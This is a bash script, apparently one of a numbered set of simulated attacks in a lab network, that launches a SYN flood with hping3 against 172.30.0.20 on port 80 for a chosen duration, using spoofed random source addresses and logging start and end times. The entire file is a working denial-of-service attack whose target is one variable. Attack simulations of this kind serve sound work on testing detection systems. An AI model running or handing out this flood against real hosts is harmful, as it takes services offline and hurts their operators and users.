#!/bin/bash
# 2. DDoS Attack - SYN flood using hping3
set -e

TARGET="172.30.0.20"
TARGET_PORT=80
DURATION=${1:-30}
LOG_FILE="/tmp/attack_logs/ddos.log"

echo "[$(date '+%Y-%m-%d %H:%M:%S')] START ddos attack (duration=${DURATION}s)" | tee -a "$LOG_FILE"

# SYN flood: random source IPs, high rate, target port 80
hping3 -S --flood -p $TARGET_PORT --rand-source $TARGET 2>&1 &
HPING_PID=$!

sleep $DURATION
kill $HPING_PID 2>/dev/null || true
wait $HPING_PID 2>/dev/null || true

echo "[$(date '+%Y-%m-%d %H:%M:%S')] END ddos attack" | tee -a "$LOG_FILE"
